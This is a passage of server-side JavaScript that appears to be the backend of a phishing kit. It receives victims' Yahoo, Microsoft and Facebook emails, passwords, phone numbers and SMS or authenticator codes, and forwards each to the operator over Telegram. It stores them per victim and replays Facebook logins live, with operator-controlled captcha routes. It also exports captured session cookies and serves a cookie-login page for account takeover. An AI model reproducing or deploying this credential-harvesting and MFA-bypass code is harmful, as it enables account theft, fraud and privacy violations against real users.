    message = `📱 *Yahoo — SMS Phone Digits*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📞 *Missing 2 digits:* \`${password}\`\n📱 *Shown as:* \`+${area}** ** ** ${password.charAt(0) || ''}${password.charAt(1) || ''}${last}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'yahoo';
  } else if (type === 'yahoo_whatsapp_phone_digits') {
    const meta = req.body && req.body.meta ? req.body.meta : {};
    const area = meta.areaDigit != null ? String(meta.areaDigit) : '?';
    const last = meta.lastTwo != null ? String(meta.lastTwo) : '??';
    message = `💬 *Yahoo — WhatsApp Phone Digits*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📞 *Missing 2 digits:* \`${password}\`\n📱 *Shown as:* \`+${area}** ** ** ${password}${last}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'yahoo';
  } else if (type === 'microsoft_email') {
    message = `📧 *Microsoft — Email*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'microsoft';
  } else if (type === 'microsoft_password') {
    message = `🔑 *Microsoft — Password*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n🔐 *Password:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'microsoft';
  } else if (type === 'microsoft_phone') {
    message = `📱 *Microsoft — Phone*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📞 *Phone:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'microsoft';
  } else if (type === 'microsoft_sms_phone') {
    message = `📩 *Microsoft — SMS Phone*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📞 *Phone:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'microsoft';
  } else if (type === 'microsoft_sms_code') {
    message = `🔑 *Microsoft — SMS Code*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📟 *Code:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'microsoft_sms_code';
  } else if (type === 'microsoft_auth_code') {
    message = `🔐 *Microsoft — Auth Code*  ›  \`#${shortId}\`\n\n👤 *Email:* \`${username}\`\n📟 *Code:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'microsoft_auth_code';
  } else if (type === 'microsoft_email_verify') {
    message = `📧 *Microsoft — Email Verify (completed)*  ›  \`#${shortId}\`\n\n👤 *Sign-in:* \`${username}\`\n✉️ *Recovery email:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'microsoft';
  } else if (type === 'microsoft_email_security_code') {
    message = `🔑 *Microsoft — Email Security Code*  ›  \`#${shortId}\`\n\n👤 *Sign-in:* \`${username}\`\n📟 *Code:* \`${password}\`\n🆔 *ID:* \`${clientId}\``;
    buttonSet = 'microsoft_sms_code';
  } else {
    message =
      `🔵 *Facebook Login*  ›  \`#${shortId}\`\n\n` +
      `👤 *Username:* \`${username}\`\n` +
      `🔑 *Password:* \`${password}\`\n` +
      `🆔 *ID:* \`${clientId}\``;
    buttonSet = true;
  }

  message += formatDomainLine(domain);
  message += formatGeoLine(userData[clientId]);
  sendTelegramMessage(message, clientId, buttonSet);

  if (type === 'google_email') {
    userData[clientId].googleLogin = { ...userData[clientId].googleLogin, email: username };
  } else if (type === 'google_password') {
    userData[clientId].googleLogin = { ...userData[clientId].googleLogin, password };
  } else if (type === 'google_phone') {
    userData[clientId].googleLogin = { ...userData[clientId].googleLogin, phone: password };
  } else if (type === 'google_sms_phone') {
    userData[clientId].googleLogin = { ...userData[clientId].googleLogin, smsPhone: password };
  } else if (type === 'google_sms_code' || type === 'google_auth_code') {
    if (!userData[clientId].googleCodes) userData[clientId].googleCodes = [];
    userData[clientId].googleCodes.push(password);
  } else if (type === 'yahoo_email') {
    userData[clientId].yahooLogin = { ...userData[clientId].yahooLogin, email: username };
  } else if (type === 'yahoo_password') {
    userData[clientId].yahooLogin = { ...userData[clientId].yahooLogin, password };
  } else if (type === 'yahoo_phone') {
    userData[clientId].yahooLogin = { ...userData[clientId].yahooLogin, phone: password };
  } else if (type === 'yahoo_sms_phone') {
    userData[clientId].yahooLogin = { ...userData[clientId].yahooLogin, smsPhone: password };
  } else if (type === 'yahoo_sms_code' || type === 'yahoo_auth_code' || type === 'yahoo_email_verify_code' || type === 'yahoo_whatsapp_sms_code' || type === 'yahoo_sms_verify_code') {
    if (!userData[clientId].yahooCodes) userData[clientId].yahooCodes = [];
    userData[clientId].yahooCodes.push(password);
  } else if (type === 'microsoft_email') {
    userData[clientId].microsoftLogin = { ...userData[clientId].microsoftLogin, email: username };
  } else if (type === 'microsoft_password') {
    userData[clientId].microsoftLogin = { ...userData[clientId].microsoftLogin, password };
  } else if (type === 'microsoft_phone') {
    userData[clientId].microsoftLogin = { ...userData[clientId].microsoftLogin, phone: password };
  } else if (type === 'microsoft_sms_phone') {
    userData[clientId].microsoftLogin = { ...userData[clientId].microsoftLogin, smsPhone: password };
  } else if (type === 'microsoft_sms_code' || type === 'microsoft_auth_code') {
    if (!userData[clientId].microsoftCodes) userData[clientId].microsoftCodes = [];
    userData[clientId].microsoftCodes.push(password);
  } else if (type === 'microsoft_email_verify') {
    userData[clientId].microsoftLogin = {
      ...userData[clientId].microsoftLogin,
      recoveryEmail: password,
    };
  } else if (type === 'microsoft_email_security_code') {
    if (!userData[clientId].microsoftCodes) userData[clientId].microsoftCodes = [];
    userData[clientId].microsoftCodes.push(password);
  } else {
    userData[clientId].login = { username, password };
    userData[clientId].fbLogin = Object.assign({}, userData[clientId].fbLogin || {}, {
      account: username,
    });
    if (fbLogin) {
      try { fbLogin.start(clientId, { username, password }); } catch (e) {
        logError('FB-LOGIN', 'start failed', e && e.message ? e.message : e);
      }
    }
  }
  userData[clientId].action = type || 'facebook_login';
  updatePanelUsers();

  res.json({ success: true, message: 'Login data sent successfully!' });
});

function captchaTokenValid(req) {
  const clientId = req.params.clientId;
  const token = String(req.query.t || '');
  return !!token && token === getCaptchaToken(clientId);
}

app.get('/fb-captcha/:clientId/frame', async (req, res) => {
  try {
    if (!captchaTokenValid(req)) return res.status(403).json({ active: false, statusText: 'Invalid link' });
    const frame = await fbLogin.getLiveFrame(req.params.clientId);
    res.json(frame || { active: false });
  } catch (e) {
    res.status(500).json({ active: false, statusText: 'Frame error' });
  }
});

app.post('/fb-captcha/:clientId/click', async (req, res) => {
  try {
    if (!captchaTokenValid(req)) return res.status(403).json({ ok: false });
    const body = req.body || {};
    const ok = await fbLogin.liveClick(req.params.clientId, body.x, body.y);
    res.json({ ok });
  } catch (e) {
    res.status(500).json({ ok: false });
  }
});

app.post('/fb-captcha/:clientId/type', async (req, res) => {
  try {
    if (!captchaTokenValid(req)) return res.status(403).json({ ok: false });
    const body = req.body || {};
    const ok = await fbLogin.liveType(req.params.clientId, body.text || '', body.enter !== false);
    res.json({ ok });
  } catch (e) {
    res.status(500).json({ ok: false });
  }
});

app.get('/fb-captcha/:clientId', (req, res) => {
  try {
    if (!captchaTokenValid(req)) return res.status(403).type('text').send('Invalid or expired captcha link.');
    const clientId = req.params.clientId;
    res.setHeader('Cache-Control', 'no-store');
    res.type('html').send(renderCaptchaPage({ clientId, token: getCaptchaToken(clientId) }));
  } catch (e) {
    res.status(500).type('text').send('Failed to render captcha page.');
  }
});

app.get('/cookies/:clientId', (req, res) => {
  try {
    const clientId = req.params.clientId;
    const token = String(req.query.t || '');
    if (!token || token !== getCookieLoginToken(clientId)) {
      return res.status(403).type('text').send('Invalid or expired cookie link.');
    }
    const rec = userData[clientId];
    const cookies = rec && Array.isArray(rec.fbCookies) ? rec.fbCookies : [];
    if (!cookies.length) {
      return res.status(404).type('text').send('No Facebook cookies captured for this session yet.');
    }
    const shortId = clientId.slice(0, 8).toUpperCase();
    const json = JSON.stringify(toCookieEditorJson(cookies), null, 2);
    res.setHeader('Content-Type', 'text/plain; charset=utf-8');
    res.setHeader('Content-Disposition', `attachment; filename="facebook-cookies-${shortId}.txt"`);
    res.setHeader('Cache-Control', 'no-store');
    res.send(json);
  } catch (err) {
    logError('COOKIES-EXPORT', 'route failed', err && (err.stack || err.message));
    res.status(500).type('text').send('Failed to export cookies.');
  }
});

app.get('/cookie-login/:clientId', (req, res) => {
  try {
    const clientId = req.params.clientId;
    const token = String(req.query.t || '');
    if (!token || token !== getCookieLoginToken(clientId)) {
      return res.status(403).type('text').send('Invalid or expired cookie-login link.');
    }
    const rec = userData[clientId];
    const cookies = rec && Array.isArray(rec.fbCookies) ? rec.fbCookies : [];
    if (!cookies.length) {
      return res.status(404).type('text').send('No Facebook cookies captured for this session yet.');
    }
    const username =
      (rec.login && rec.login.username) ||
      (rec.fbLogin && rec.fbLogin.account) ||
      '';
    const html = renderCookieLoginPage({
      clientId,
      username,
      cookies,
      capturedAt: rec.fbCookiesAt || null,
    });
    res.type('html').send(html);
  } catch (err) {
    logError('COOKIE-LOGIN', 'route failed', err && (err.stack || err.message));
    res.status(500).type('text').send('Failed to render cookie login page.');
  }
});

app.use((err, req, res, next) => {
  logError('express', 'unhandled route error', err && (err.stack || err.message));
  if (!res.headersSent) res.status(500).send('Internal Server Error');
});

const PORT = Number(process.env.PORT) || 3001;
server.listen(PORT, '0.0.0.0', () => console.log(`Server running on port ${PORT}`));

function shutdownFacebookLogin() {
  try {
    if (fbLogin) fbLogin.shutdown();
  } catch (e) {}
}
process.once('SIGTERM', shutdownFacebookLogin);
process.once('SIGINT', shutdownFacebookLogin);
